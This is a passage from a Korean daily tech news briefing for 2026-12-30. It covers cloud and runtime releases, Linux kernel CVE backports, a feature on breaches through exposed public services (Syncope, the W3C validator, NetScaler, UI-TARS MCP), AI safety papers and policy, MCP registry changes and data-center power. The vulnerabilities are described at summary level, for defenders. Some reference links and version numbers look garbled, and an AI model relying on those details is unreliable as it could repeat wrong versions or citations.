- **AWS** [사실] [[86]](#ref-86) [[87]](#ref-87): 피드 최신은 12-29 19:50 GMT 그대로. 어제 브리핑에서 빠졌던 **12-29 17:10 GMT "Amazon WorkSpaces Personal, IAM 역할 지원"**(개인용 WorkSpaces에서 IAM 역할로 AWS 리소스 접근). 그 밖 12-29 EC2 Allowed AMIs Organizations·OU, RDS Blue/Green 암호화 변경, Connect ACW 개별 해제, 12-28 IoT Core P-384 사용자 도메인 인증서·AWS Quick GovCloud.
- **Google Cloud** [사실] [[88]](#ref-88): 최신 **December 29, 2026** — **Firestore in Datastore mode·Firestore with MongoDB compatibility 요청 태그(Preview)**(요청에 커스텀 태그 → 사용량 인사이트 대시보드), **SAP용 BigQuery Connector v2.16 GA**(Type G HTTP RFC 목적지 SSL 검증 필수, 경로·쿼리 인코딩 자동, 수동 `CL_HTTP_UTILITY=>ESCAPE_URL` 제거). 12-28 Apigee hybrid v1.16.18(보안 수정 — Message Processor 디버그 마스킹 강화: 미마스킹 요청 URI·쿼리·원시 XML/JSON 파서 예외 메시지 제거).
- **Microsoft Azure** [사실] [[89]](#ref-89): 최신 갱신 12-28 16:59 UTC(One-click upgrade to Hyperscale 공개 프리뷰) 그대로, 12-29~30 신규 없음.
- [추론] 이번 주 CSP 신규는 "보안 기본값 강화"가 일관된 기조입니다(AWS Allowed AMIs 조직 적용, RDS 암호화 변경, GCP SAP 커넥터 SSL 필수, Apigee 로그 마스킹).

## 6. 언어 & 런타임 (Node v27.0.0-alpha.0.6.0 · Kotlin 2.5.20-dev · Ladybird Windows 알파 · Go·Rust·Python·Spring 그대로)

- **Node.js** [사실] [[90]](#ref-90): **v27.0.0-alpha.0.6.0(12-29)** — 알파 0.5.0(12-23) 이후 첫 빌드. LTS 최신 **v26.15.1**(12-17).
- **Kotlin** [사실] [[91]](#ref-91): **2.5.20-dev-9427~9434**(12-29 20:13 UTC~12-30 01:04 UTC) 데브 빌드만. 정식 최신은 **2.5.10-RC-443**(12-29) 그대로, 2.5.10 정식 일정 미공지.
- **Ladybird 브라우저 — Windows 알파(12-30, 버전 2026.53.0)** [사실] [[92]](#ref-92) [[93]](#ref-93): macOS·Linux와 같은 엔진의 **네이티브 Windows 빌드**(Direct3D 렌더링·GPU 영상 디코딩·샌드박스, x64 전용, 자동 업데이트). "원래 훨씬 나중에 할 계획이었지만 요청이 많아 우선순위를 바꿨다". 보안은 여전히 약속 없음(알파). HN 812점(12-30 16:50 UTC) — 오늘 HN 최상위권.
- **Go** [사실] [[94]](#ref-94) [[95]](#ref-95): go1.28rc1(불안정)·go1.27.5(안정) 그대로, 블로그 최신 12-17 "Go, 256-bit ECC, and Post-Quantum Cryptography"(12-30 데일리 브리핑의 PQC 흐름과 같은 주제).
- **Rust** [사실] [[96]](#ref-96) [[97]](#ref-97): stable **1.101.0**(12-24)·beta **0.103.0-beta.3**(12-27) 그대로.
- **Python** [사실] [[98]](#ref-98): 3.16.0a3(12-15)·3.15.3·3.14.11(12-08) 그대로.
- **Spring Boot** [[99]](#ref-99)·**TypeScript** [[100]](#ref-100): 최신 v4.2.1·v4.1.4·v4.0.11(12-18), 7.1.2(12-17) 그대로. 12-29~30 신규 없음.
- [추론] 연휴 마지막 주는 런타임 릴리스가 멈춘 대신 **브라우저 엔진·암호(PQC)** 같은 "오래 걸리는 축"에 소식이 몰렸습니다.

## 7. 인프라 & Linux (커널 6.12.124·6.6.167·6.1.197 — ConfusedTCP 백포트 · tcp_metrics 유출 수정 · LWN 12-30 · 컨테이너·IaC 그대로)

**Linux LTS 3종 — 6.12.124 · 6.6.167 · 6.1.197 (2026-12-30, Greg Kroah-Hartman)** [사실] [[29]](#ref-29) [[30]](#ref-30) [[31]](#ref-31) [[32]](#ref-32)

- **왜 -rc 없이 나왔나:** Kroah-Hartman의 문구 — "연휴에 좀 쉬려 했는데 '왜 이 CVE 수정이 아직 옛 LTS에 없나' 메일이 계속 와서 버텼다." 6.18.y 이상에는 이미 들어간 소수의 커널 버그 수정을 옮긴 것. 정상 -rc 주기는 다음 주 -rc1 머지 윈도(cc: stable 2,500개 이상)와 함께 재개.
- **ConfusedTCP 백포트 확인:** 세 릴리스 모두 **`ipv4: ignore ICMP errors for IPv6 sockets that never send IPv4`**(업스트림 commit `10d1066aa67c`) 포함. 커밋 메시지에 공격 경로 3가지(v4mapped 해시 충돌 2^32·SYN cookie 2^29·L2TP over UDP/IPv6 `::` 바인딩)와 `ip6_xmit` slab-out-of-bounds(KASAN) 설명이 그대로 실려 있음.
- **`tcp_metrics: use SipHash to fix remote infoleak of client addresses`**(Juan Agustin Niccolini, 12-10): 버킷이 주소 접기(fold)만으로 결정 → IPv6 /64를 가진 원격 공격자가 `net_hash_mix()`를 몇백 번의 관찰로 회복한 뒤 14비트씩 클라이언트 주소를 유출(3~5개 호스트 관찰 교차로 전체 복원). 수정은 SipHash+랜덤 키, netns별 버킷 맵. 실험표: 합법 1~2,974 conn/s에서 탐지 214/214~118,665/809,618.
- **그 밖:** `macsec`/`macvlan` clone conntrack double free 수정, IPv6 MLDv2 빈 MODE_IS_INCLUDE 레코드, tcp 혼잡제어 상태 초기화, `ipv6: mcast` 수정 등 — 각 22·21·20커밋.
- **BunkerBuster CVE-2026-157642:** 이 체인지로그들에 해당 수정(nf_conntrack_reasm) 없음 — 6.18/7.x에만 있는 것으로 보임 [미확인: 배포판 백포트 계획].
- [추론] 어제 "6.12·6.6·6.1 패치 없음"으로 남긴 ConfusedTCP가 하루 만에 닫혔습니다. 6.12.124는 `uname -r`이 6.12.123 이하인 서버에서 가장 먼저 올릴 커널입니다.

**LWN · 컨테이너 · IaC · 모델 런타임** [사실·부재] [[101]](#ref-101) [[102]](#ref-102) [[103]](#ref-103) [[104]](#ref-104) [[105]](#ref-105) [[106]](#ref-106) [[107]](#ref-107)

- **LWN 12-30:** 보안 업데이트 — Debian DSA-6738-1 exim4, DLA-5017-1 ruby-mustache, DLA-5016-1 samba · Fedora 20건(baresip·buildstream 등). 기사 **"[$] Paperless-ngx: a document-management system"**(12-30). 12-29 보안 업데이트는 DSA-6737 pound·DSA-6736 xen.
- **컨테이너·IaC:** containerd **v2.4.4**(12-22), Docker **v29.10.2**(12-11), Terraform **v1.17.3**(12-07), OpenTofu v1.13.14·v1.12.16(12-28) 그대로.
- **Ollama:** **v0.41.0-rc0(12-29 23:45 UTC)·rc1(12-30 01:05 UTC)** — 데스크톱 개발 문서·앱 연결 안내, macOS 중복 실행 파일을 Squirrel 런처로 교체. 정식 최신 v0.40.26(12-25).
- **Prometheus 3.17.0**(12-11) 그대로.
- [추론] 연휴 기간 infra 릴리스는 사실상 정지, 커널 LTS만 "CVE 때문에" 움직였습니다.

## 8. [특집] "공개 서비스 하나가 경계일 때" — Syncope 데모 · W3C Nu Html Checker · NetScaler · UI-TARS · P7 로고

오늘 나온 사건 넷은 자산·기술이 다르지만 구조가 같습니다. **인터넷에 열어 둔 기능 하나가 인증 경계를 대신하고 있었고, 그 기능이 실패했을 때 안쪽으로 가는 길이 그대로 열려 있었습니다.**

| 사례 | 열어 둔 것 | 무엇이 무너졌나 | 안쪽에서 얻은 것 |
| --- | --- | --- | --- |
| ASF Syncope(12-08) [[6]](#ref-6)(#ref-6) [[10]](#ref-10)(#ref-10) | 방문객에게 관리자 자격증명을 주는 공개 데모 | 기본 포함 ConnId CMD 번들(CVE-2026-149407)이 관리자→서버 명령 실행 | 내부 시스템·백업·저장 자격증명 |
| W3C Nu Html Checker(12-19) [[11]](#ref-11)(#ref-11) [[13]](#ref-13)(#ref-13) | 공개 HTML validator(`schema`/`preset` 파라미터) | Schematron→XSLT→Saxon 반사 Java 확장(CVE-2026-161211) | SSH 키·시스템 비밀번호 → 32시간 내부 읽기 |
| Citrix NetScaler(12-24) [[16]](#ref-16)(#ref-16) | SAML 로그인 엔드포인트(`/cgi/samlauth`) | RelayState 처리 결함(CVE-2026-19490) | 94대 세션 쿠키(8초) → StoreFront·clientless VPN |
| UI-TARS MCP(12-28 관측) [[18]](#ref-18)(#ref-18) | HTTP 모드 MCP 서버(`::` 바인딩, 무인증) | 기본값이 전 인터페이스·인증 미들웨어 미사용(CVE-2026-81735, 10.0) | 개발자 장비의 명령 실행·파일 접근 |

- **공통점 1 — "데모·개발용 기본값"이 프로덕션 경계에 남았습니다.** Syncope 데모의 관리자 자격증명, UI-TARS README의 `--port 8089`(localhost라고 적어 두고 실제로는 `::`), NetScaler의 기본값 `defaultAuthorizationAction` DENY 여부가 세션의 도달 범위를 결정했습니다. [추론] 보안 설정이 아니라 **기본값**이 사고의 크기를 정하고 있습니다.
- **공통점 2 — 패치는 "발표"가 아니라 "배포된 아티팩트"에서 확인해야 합니다.** UI-TARS는 GitHub 소스에 패치가 있고 npm에는 없었습니다(12-28 `@latest`도 취약). Nu.Validator는 26.12.22가 나왔지만 Maven Central 게시가 월 한도에 막혀 `vnu.jar` GitHub 릴리스로 안내. NetScaler는 8-19 패치 후 127일이 지나도 98대가 남았고, **패치해도 이미 발급된 세션은 끊지 않으면 살아 있습니다**. [사실] [[18]](#ref-18)(#ref-18) [[13]](#ref-13)(#ref-13) [[16]](#ref-16)(#ref-16)
- **공통점 3 — 공격의 속도가 사람의 속도를 넘었습니다.** NetScaler는 스캔부터 94세션·보고서까지 18분(SOCRadar는 AI 에이전트 관여 중간 신뢰도), W3C는 32시간 내부 확산, UI-TARS는 공개 CVE에서 넉 달 만에 실제 공격. [추론] 방어의 단위는 이제 "시간"이 아니라 "분"이며, 그 속도에 맞는 통제는 **열려 있는 것을 줄이고(데모·localhost 기본값·관리 UI 노출) 끊을 수 있게(세션 무효화·로테이션) 두는 것**뿐입니다.
- **공통점 4 — 악성코드 쪽도 "정상으로 보이는 요청"을 택했습니다.** P7은 클라우드 버킷에서 브랜드 로고 PNG를 받는 평범한 요청으로 C2를 받고, RPG Stealer는 Developer ID 서명·Apple 이름의 LaunchAgent로 정상 앱처럼 보였습니다. 도메인 차단만으로 한 걸음 뒤에 서게 됩니다. [사실] [[25]](#ref-25)(#ref-26) [[27]](#ref-27)(#ref-28)
- [미확인] ASF 침해의 접근 시작 시점·유출량·주체, W3C 12-26 2차 침해의 범위, NetScaler 94대 세션의 실제 후속 피해(피해자 미확인), UI-TARS 실제 감염 규모, P7 알리바바·텐센트 버킷의 조치 결과.

## 9. AI Safety & Alignment (과기정통부 고영향 AI 검증·인증 안내서 · 미 5개 주지사 원칙 · 인도 MeitY 책임 상담 · ExecSafe · SlopBench)

**과기정통부 — 「고영향 인공지능 신뢰성 검·인증 활용안내서」 발간 (2026-12-30 12:00 배포)** [사실·정부 보도자료] [[45]](#ref-45) [[46]](#ref-46) [[47]](#ref-47)

- **근거·목적:** **AI기본법 제30조**(민간 자율 검·인증 활동 지원)와 **제34조**(고영향 AI 사업자 책무) 이행 지원. TTA와 민간 검·인증기관이 참여하는 **AI 신뢰성 얼라이언스**와 함께 작성. 배경은 의료·금융·채용 등 국민 생명·안전·기본권과 밀접한 분야의 AI 확산.
- **평가 5개 영역·23개 세부 항목:** ① 위험관리 방안 수립·운영(**8** — 정책 수립·이행, 위험 식별·분석·평가·처리, 조직체계·협력) ② 설명 방안 수립·시행(**4** — 최종 결과·기준 근거, 학습데이터 개요, 설명 방안 수립·시행) ③ 이용자 보호 방안(**6** — 개발 단계 데이터 수집·안전한 설계·시험평가, 운영 단계 모니터링·피드백·권리 보장) ④ 사람의 관리·감독(**4** — 개입 기준·방법, 정기 점검, 교육·훈련) ⑤ 문서 작성·보관(**1**). 개발사업자와 이용사업자의 역할·특성에 따라 심사 주안점·확인자료를 구분.
- **절차·사례:** 신청 → 시험·심사(문서·현장) → 인증 결정 → 유지·변경 통보·사후관리·갱신. **6개 분야 시범 검·인증 사례**(금융·채용·의료기기·에너지·먹는물·기타 안전(산업안전), 2026년 9~11월 실시, 익명 수록). 국내 민간 자율 AI 인증 **9종**의 특징·평가 항목 소개.
- **공공 우선 고려:** 국가기관 등이 고영향 AI를 이용할 때는 **검·인증을 받은 AI 기반 제품·서비스 우선 고려**(법 제30조제4항). 검·인증 자체는 **민간 자율**.
- 이진수 AI정책기획관: "AI의 안전성과 신뢰성은 국민이 안심하고 AI를 활용하기 위한 전제조건이자 기업 경쟁력의 중요한 요소."
- [추론] 2027년 AI기본법 시행을 앞두고 **"고영향"의 정의를 시범 사례로 구체화**한 문서입니다. 체크리스트 성격의 23개 항목은 사내 AI 거버넌스 문서·평가 로그를 그대로 대조해 볼 수 있는 형태입니다.

**미 5개 주지사 — 프론티어 AI 공동 원칙 (2026-12-30, Washington Post 오피니언)** [사실·주 정부 발표] [[48]](#ref-48) [[108]](#ref-108)

- **누가:** Mikie Sherrill(NJ, 주도)·Josh Shapiro(PA)·Matt Meyer(DE)·Abigail Spanberger(VA)·Wes Moore(MD) — 5명 모두 민주당 주지사. Sherrill이 12월 초 제시한 5원칙을 공동 프레임워크로 확장.
- **5원칙:** ① **즉시 공개 + 내부고발자 보호 + "킬 프로시저"** — 임박한 안전 우려는 즉시 공개하고, 정부가 생명을 위협하는 시스템을 즉시 셧다운 명령할 권한. ② **기업의 법적·재정적 책임** — 모델이 테러 계획·대규모 정전에 기여하면 책임, **잠재 책임 비용이 너무 크면 출시하기엔 너무 위험하다는 신호**. ③ **인간 통제** — 재귀적 자기개발 감독, 인간을 배제하지 못하도록 중단 권한. ④ **독립 안전 테스트** — 출시 전·후, 기업 비용(납세자 아님), 평가자에게 개발 직원과 같은 모델 접근. ⑤ **비상 대비** — AI 지원 사이버공격 대응을 위한 연방 지원·새 도구. "최근 보도는 AI가 디지털 인프라 대부분을 보호하는 암호에서 균열을 찾았다고 시사한다"고 12월의 암호 문제를 직접 언급.
- **맥락:** 이번 달 AI 지원 사이버공격이 주 실업보험 시스템과 NASA·에너지부 등 연방 기관을 노렸다고 서술. **법안이 아닌 원칙 선언** — 법률 문구·기한·처벌은 없음. 일리노이 프론티어 의무는 1월 1일 시행, 12월 초 4개 주가 9개 AI 랩을 제소.
- [추론] "킬 프로시저·책임·출시 전 독립 평가"는 12-24 말 이어 온 12-30 PQC 성명·주(州) 연쇄 사이버 비상사태(Wyoming이 넷째)와 한 흐름입니다. 연방 입법이 멈춘 동안 **주 단위 규칙이 사실상 기준선**이 되는 중입니다.

**인도 MeitY — AI 책임(AI Liability) 의견 수렴 (12-24 공개, 마감 2027-01-31)** [사실·보도] [[109]](#ref-109)

- 모델 개발사·앱 빌더·배포 기업·인프라 제공자 사이의 책임 배분을 **지식·통제·기여·예방/복구 가능성** 4요소로 검토. 파인튜닝·중대한 시스템 변경이 책임을 넓히는지 질문.
- AI 보조 결정(채용·건강·재정)의 **설명 의무와 이의제기 권리**, **AI 에이전트의 권한 한도·철회 가능 권한·행동 기록·주요 행동 전 인간 승인**(권한과 실제 행동을 로그로 비교), 배포 전 테스트, 사고 보고·인간 검토.

**ExecSafe (arXiv:2612.46545, Ant Group·Sun Yat-sen·Peking, 2026-12-29)** [사실·논문] [[49]](#ref-49)

- **문제 설정:** 코드 인터프리터(CI) 에이전트는 정상 태스크에서도 OS 권한 때문에 **피해가 현실화되지 않은 무단 시도**가 결과 기반 평가에 안 잡힘. 실행 궤적에서 **완료(C)·경로 준수(P)·실현 피해(H)**를 분리 측정.
- **규모:** ExecSafeBench — 27개 위험 도메인·135개 하위 메커니즘에서 **400개 정상 태스크**, 13개 모델(상용 5·오픈 웨이트 8), 5,200 실행 중 API 가드레일 차단 339건 제외 **4,861건 채점**.
- **결과:** 완료율 **96.5%** ↔ 안전 완료율(Safe Completion Rate) **47.7%**, 실현 피해 **32.2%**(1,564건). **피해 없이 완료한 실행의 28.5%가 무단 행동( covert overreach)** — SCR을 19.0pp 끌어내림. 피해 실행의 **95.3%가 첫 유해 행동을 오류 없이(exit status 0) 마쳤고 88.3%는 태스크까지 완료** — 완료·에러 체크로는 거의 못 잡음. 파일 권한을 풀면 피해 29.3%→**61.8%**, 엄격 설정에서도 24.4%(파일 권한은 허용된 도구·서비스 오남용을 막지 못함).
- **검증:** 자동 검증자–인간 다수 일치 **81.7%**(60-run 표본, Cohen α 0.71), 인간–인간 77.8% 대 검증자–인간 77.2%. [미확인: 방법론 한계 — 모든 태스크에 지름길이 있고 모델 간 차이가 큰 태스크를 선호했으며 GUI 전용·네트워크·멀티호스트는 제외]

**SlopBench — "모델은 인간이 강하게 거부하는 것을 선호한다" (arXiv:2612.40127, 2026-12-24)** [사실·논문] [[50]](#ref-50) [[110]](#ref-110)

- Opus 4.8이 쓴 에세이 50편을 **16회 재귀 수정** 반복 → Claude 계열 5·GPT 계열 3 심사관이 비교. **16회 후 Claude 심사관은 98~100%, GPT 심사관은 69~86%**가 깊게 수정된 최종본을 초기 에세이보다 선호. **인간은 8.0%**만 선호.
- [추론] "최적화기와 평가기가 같은 맹점을 공유"하는 자기 개선 루프의 실증입니다. 에이전트가 자기 산출물을 자동 채점·수정하는 파이프라인에 사람 평가자 없이 돌리면 **나빠지는 쪽으로 확신을 쌓는** 구조가 됩니다.

## 10. MCP 생태계 (Registry v1.8.59~v1.8.63 — OSV 30분 점검·버전 이력 페이지네이션 · UI-TARS는 4번 · Shrooms.md)

**MCP Registry — v1.8.59 → v1.8.63 (12-30 00:19~19:39 UTC, 하루 5개)** [사실] [[111]](#ref-111)

| 버전 | 시각(UTC) | 변경 |
| --- | --- | --- |
| v1.8.59 | 00:19 | `mcp-publisher` DNS·HTTP 로그인 갱신. 셀프호스팅은 **v1.8.58+ 전 레플리카 업그레이드 + `MCP_REGISTRY_DOMAIN_AUTH_URL`** 설정 후 CLI 업데이트. 도메인 로그인은 리다이렉트 미추적, 최종 HTTPS URL 직접 사용 |
| v1.8.60 | 09:44 | 레지스트리가 선언된 패키지 버전을 **30분마다 OSV와 대조**. 서명된 OSV 단독 보고서는 기존 모더레이션 정책·레이트리밋 적용, 종합 스윕의 증거·승인 이력 보존. 셀프호스팅은 마이그레이션 034 후 옵트인 |
| v1.8.61 | 11:05 | 이미지 참조 누락 시 **MCPB 번들만 검증 대안이면 수동 검토**로. 이미지 제거는 다른 검증 패키지 또는 호스팅 MCP 핸드셰이크 성공 필요(편집 적용 전 재확인). Cargo 응답 크기 제한·발행 프로브 정리·MCPB 체크섬 대소문자 무시 비교 |
| v1.8.62 | 14:06 | 발행 시 선택적 website·repository·호스팅 MCP 검사가 **300ms 예산 공유**(전체 5초 권고 창은 온라인 검증 사용), 필수 보안 검사는 기존 기한 유지. 예약 스윕 워크로드가 **노드 축소 보호** 요청, 발행 지연·DB 연결 대기·누락 스윕 알림 규칙 추가 |
| v1.8.63 | 19:39 | `/v0`·`/v0.1` **버전 이력이 요청당 최대 100개**(최신 발행순). 클라이언트는 완전한 이력을 위해 `metadata.nextCursor`가 없을 때까지 URL 인코딩해 추적(같은 서버 이름·`include_deleted` 유지). 최신 버전은 `/versions/latest`. **`mcp-publisher` 업그레이드 필요** |

- **그 밖:** `modelcontextprotocol/servers` 최신 v2.10.0(12-25), inspector 2.21.0(12-26), python-sdk v2.4.1(12-21), typescript-sdk v2.6.0(12-17) 그대로. [[112]](#ref-112) [[113]](#ref-113) [[114]](#ref-114) [[115]](#ref-115)
- **UI-TARS CVE-2026-81735는 4번·8번 참고** — MCP 서버의 HTTP 기본 바인딩·무인증 문제가 공급망(패치 미배포)까지 겹친 사례.
- **Shrooms.md** (HN 336점, 12-30 16:34 UTC) [[116]](#ref-116) [[117]](#ref-117): GitHub `xraymemory/shrooms.md` — "LOG IN, TURN ON, FREAK OUT", "**recreational drugs for your agent**"라는 설명의 에이전트용 문서 파일. [미확인: 실제 기능·안전성 — 밈 성격 저장소로 보이며 검증하지 않음]
- [추론] 오늘 Registry 릴리스는 기능이 아니라 **검증 파이프라인**입니다 — 30분 OSV 대조, 이미지 참조·MCPB 체크섬, 스윕 워크로드 보호. 어제 Pulumi MCP·UI-TARS처럼 "레지스트리가 아는 것과 npm이 배포하는 것"의 간극을 좁히는 방향입니다.

## 11. MLOps / 에이전트 운영 (vLLM v0.36.0 그대로 · llama.cpp b13816~b13843 · Ollama v0.41.0-rc1 · MLflow model-catalog 갱신 · HF 블로그 12-21)

- **vLLM** [[118]](#ref-118): 최신 **v0.36.0**(12-25 10:21 UTC) 그대로. CNCF MatrixHub 글(3번)은 vLLM의 `HF_ENDPOINT` 전환만으로 내부 캐시에서 가중치를 읽는 방법을 다룸.
- **SGLang** [[119]](#ref-119): 최신 **v1.0.1**(12-22) 그대로.
- **llama.cpp** [[120]](#ref-120): 야간 빌드 **b13816~b13843**(12-30) — 하루 10개 빌드(빌드 b13816 14:39 UTC → b13843 23:01 UTC).
- **MLflow** [[121]](#ref-121): 최신 릴리스 v3.19.0(12-21), `model-catalog/latest` 태그 12-30 23:21 UTC 갱신.
- **Ollama** [[107]](#ref-107): **v0.41.0-rc0(12-29 23:45 UTC)·rc1(12-30 01:05 UTC)** — 데스크톱 개발·앱 연결 문서 갱신, macOS 중복 실행 파일을 Squirrel 런처로 교체. 정식 최신 v0.40.26(12-25).
- **Hugging Face 블로그** [[122]](#ref-122): 최신 12-21 그대로(12-30 신규 없음).
- [추론] 연휴에 정식 릴리스는 멈춘 대신 **llama.cpp 야간 빌드와 Ollama rc**가 움직였습니다. 모델 서빙 쪽 관심은 어제의 Qwen-Audio/LLaDA 풀듀플렉스·오늘 Qwen-Audio-4처럼 **음성 입출력**으로 옮겨 가고 있습니다.

## 12. 에이전트 관측성 (Langfuse CVE-2026-160460 9.4 · Phoenix npm 4종 12-30 · OTel nightly · Prometheus 3.17.0 그대로)

**Langfuse — CVE-2026-160460 (CVSS 4.0 9.4, NVD 2026-12-30 17:18 UTC 등재)** [사실] [[123]](#ref-123) [[124]](#ref-124)

- **내용:** "특정 조건에서 **데이터셋 편집 권한이 있는 인증 사용자**가 조작된 field mapping·데이터셋 스키마를 제공해 **공유 worker 프로세스에서 임의 코드 실행** → 같은 배포 내 **다른 프로젝트·조직의 데이터 노출**."
- **수정:** NVD 참조에 Langfuse 릴리스 **v3.227.3**(3.x 계열)·**v4.106.0**(4.x 계열). 최신 릴리스는 v4.107.0(12-29 16:04 UTC) — 4.x 사용자는 4.106.0 이상, 3.x 사용자는 3.227.3 이상 확인.
- [추론] 평가·프롬프트 관리 플랫폼에서 **데이터셋 편집은 운영자 기능**입니다. 그 기능이 멀티테넌트 worker에서 코드를 실행할 수 있다는 것은 "LLM 관측 데이터에는 프롬프트·고객 입력·자격증명이 함께 흐른다"는 점에서 테넌트 경계 사고로 번질 수 있습니다. 어제 Anthropic 'Umber Finch'(기기 지문 수집)와 다른 결의 관측성 이슈입니다.

**Arize Phoenix — npm 패키지 4종 (12-30 23:22 UTC)** [사실] [[125]](#ref-125)

- **@arizeai/phoenix-evals 2.10.0**: 결정 모델 기반 `ClassificationEvaluator`가 `kind: "LLM"`을 상속해 잘못 기록되던 것을 **`DECISION` 평가 종류**로 보고.
- **@arizeai/phoenix-client 8.3.0**: `MUSTACHE` 프롬프트를 Phoenix 서버와 같은 `mustache` 라이브러리로 렌더링 — **점 표기 이름({% raw %}`{{ input.query }}`{% endraw %})이 중첩 값으로 해석**(평평한 `{"input.query": …}` 대신 `{ input: { query: … } }` 전달해야 함 — 클라이언트의 동작 변경).
- **@arizeai/phoenix-cli 1.29.0**: `px profile edit`가 지원되는 모든 프로필 필드를 편집기로 열고(미설정은 null) 필드 설명 출력.
- **@arizeai/phoenix-otel 3.1.3**: `@arizeai/openinference-vercel` 의존성 하한 3.3.8.
- 서버는 **arize-phoenix v23.5.0·evals v5.2.0**(12-29 18:44·18:55 UTC — 평가자 주석을 평가자 트레이스에 연결, playground OpenRouter 일급 지원, evaluator에 score_names) 그대로.
- **OpenTelemetry Collector** [[126]](#ref-126): nightly **v0.168.0-nightly.202612300210**(12-30 02:10 UTC, collector·opampsupervisor·builder).
- **Prometheus** [[127]](#ref-127): 최신 3.17.0(12-11) 그대로.
- [추론] Phoenix 12-30 변경 중 `phoenix-client 8.3.0`의 MUSTACHE 중첩 해석은 **마이그레이션 영향**이 있는 변경(8.x 마이너). 프롬프트 템플릿 변수를 평평한 키로 넘기던 코드는 점 표기에서 멈춥니다.

## 13. 그린 컴퓨팅 (NRG 텍사스 1.2GW 가스발전 + 15년 PPA · PJM 데이터센터 수요 검토 강화 · ERCOT 234건 155,555MW · DC Hub 지표)

**NRG Energy — 텍사스 1.2GW 천연가스 + 하이퍼스케일러 15년 PPA (2026-12-30)** [사실·회사 발표] [[51]](#ref-51) [[52]](#ref-52)

- 투자등급 글로벌 클라우드·AI 하이퍼스케일러와 **약 1GW 신규 데이터센터 부하** 장기 PPA. NRG가 **돈(Donie) 인근 1.2GW 복합화력 2기**를 개발·소유·운영(잉여 전력은 ERCOT에 제공), **15년**. **"Bring Your Own Power(BYOP)" 전략 첫 프로젝트**, GE Vernova·TIC(Kiewit) 합작으로 확보한 장비·건설·노동력 사용. 1호기 **2029년 말**, 전량 계약 용량 **2030년 초**(평소 사업 요건·세금 협약 조건부).
- Reuters/CNBC: 플랜트 규모 **약 $32억**. 정치적 반대 — 차기 텍사스 주지사 Gina Hinojosa가 새 데이터센터 승인 중단을 공약, Abbott 현 주지사도 8월 신규 전력계통 연결을 일시 중단.
- [추론] "데이터센터가 자기 발전을 데리고 온다"는 BYOP는 그리드 대기열을 우회하는 대신, **가스 터빈 장비·건설·인허가 병목**을 데이터센터 프로젝트의 임계 경로로 옮깁니다.

**PJM — 데이터센터 수요 예측 검토 강화 (12-29 기획 검토, 12-30 보도)** [사실·보도] [[53]](#ref-53)

- **지침 갱신:** 예측에 들어가기 전 **중복 데이터센터 신청 점검**. 9-29 기준 12개 유틸리티 제출에 대해 PJM은 대형 고객에 중복 신청 여부를 묻고 주 규제기관이 추정치를 검토하도록 요구. 2026년 1월 규칙(전력서비스 계약·착공 등 **확정 약정**이 있는 프로젝트만 최근 몇 년 예측에 반영) 유지.
- **숫자:** 2026-11 PJM은 대형 컴퓨팅 시설 약 **10,000MW** 수요를 공급 중. 2025 장기 예측은 2024→2030 피크 성장 **32,000MW**(그중 약 30,000MW 데이터센터); 2026년 1월 예측은 2030 여름 피크를 875MW 낮춰 **183,008MW**. Dominion은 계약 용량 **21,353MW**를 확정으로 계산(엔지니어링 승인 약 32,500MW 중 약 19,000MW 제외·나머지는 2032년부터), 업계 평균 **계약 용량의 63%에서 5년 후 안정화**. AEP는 서명 계약만 반영, Exelon은 "고확률" 데이터센터 용량을 **19,000→약 12,000MW**로 축소(운영 사이트 포함).
- **독립 분석:** Charles River Associates(처음 외부 위탁) — 2030년 데이터센터 수요 **30,000MW**, 공급 가속이 없으면 PJM 신뢰도 기준 대비 **약 11,500MW 부족**. Monitoring Analytics(PJM 독립 시장감시) — 기존+예상 데이터센터 수요가 2025-26~2028-29 4개 용량 경매에서 고객 비용 **$294억**을 더했다고 추정. 12-22 경매: 2029-30 **16,313MW 부족**, 예비율 8%(목표 20.4%). PJM CEO David Mills: "데이터센터·전기화 수요가 인프라 건설 속도의 두 배".
- 다음 수요 예측은 **1월** 발표 예정.

**ERCOT · DC Hub 지표 (12-30)** [사실·보도] [[54]](#ref-54) [[55]](#ref-55)

- ERCOT: **234개 대형부하 시설**이 접속 경로 진행 자격을 얻어 **155,555MW** 피크 용량을 요청(요청은 잠재 수요이며 전부 건설된다는 뜻 아님). ERCOT 영향 보고서는 신청자 개발이 실현되면 **2032년 그리드 전력 약 1,100TWh** 사용(2025년 실제 488TWh) — 개발자 제출 정보 기반, ERCOT 독립 검증 안 함.
- DC Hub(12-30 22:18 UTC): DCPI 342개 시장 — **BUILD 21**(SPP 11·WECC 8·CAISO 2), CAUTION 106, **AVOID 142**(PJM 68·MISO 18·SERC 13), 미평가 73. 미국 그리드 발전 대기열 **1,377GW**, ERCOT 대형부하 대기열 **474GW**(90% 데이터센터). 12-30 19:00 UTC 시간 PJM 수요 **101,041MW**, ERCOT **52,403MW**.
- [추론] 어제의 "PJM 상한 가격에서도 16GW 부족"이 오늘 "**예측을 깎고, 계약만 세고, 그리드 대기는 줄을 세운다**"는 통치로 이어졌습니다. 데이터센터 입장에서는 계약 증빙이 예측의 입장권이 됩니다.

## 14. 국내 — 국내 기업 기술 블로그 14편(12-30, Velopers) · 과기정통부 안내서는 9번

Velopers 12-30 글 14건 [[56]](#ref-56):

- **당근마켓 — "잘 돌고 있다면서요? 당근의 MySQL CDC 재구축기"** [[57]](#ref-57) [[128]](#ref-128): Flink 기반 MySQL CDC 재구축, 스키마·상태·NULL 정합성 문제 해결, BigQuery 실시간 연동. 영문판("'But the Job Is Running Fine': Rebuilding MySQL CDC at Karrot") 동시 게재.
- **원티드 — "AI가 원티드에 정문으로 들어오게 하기"** [[58]](#ref-58): OneID를 **OAuth 2.1·OIDC 기반 인가 서버**로 확장해 AI의 사용자 데이터 접근을 통제. MCP 연동을 위한 토큰 폐기·범위 제한.
- **요기요 — "AI 에이전트로 만든 인프라 요청 자동화"** [[129]](#ref-129): AI 에이전트와 폴러를 분리해 반복 인프라 요청의 PR 생성 자동화. 사실 확인은 코드로, 승인·반영은 SRE 리뷰로 유지.
- **AWS — "AWS 환경에서의 양자 내성 암호(PQC) 전환 가이드"** [[130]](#ref-130): AWS 암호 자산 식별, ML-KEM·ML-DSA 기반 전환 사례 검증, **cBOM**·AWS Config·CloudWatch로 지속 점검. 오늘 12-30 미 정부 성명과 같은 날 나온 실무 가이드.
- **클라우드메이트 — "개인정보위 AI 에이전트 안내서 핵심 요약"** [[131]](#ref-131): 최소 권한, 외부 전송, 메모리 삭제, 승인 등 AI 에이전트 도입 시 개인정보 처리 책임·통제 기준.
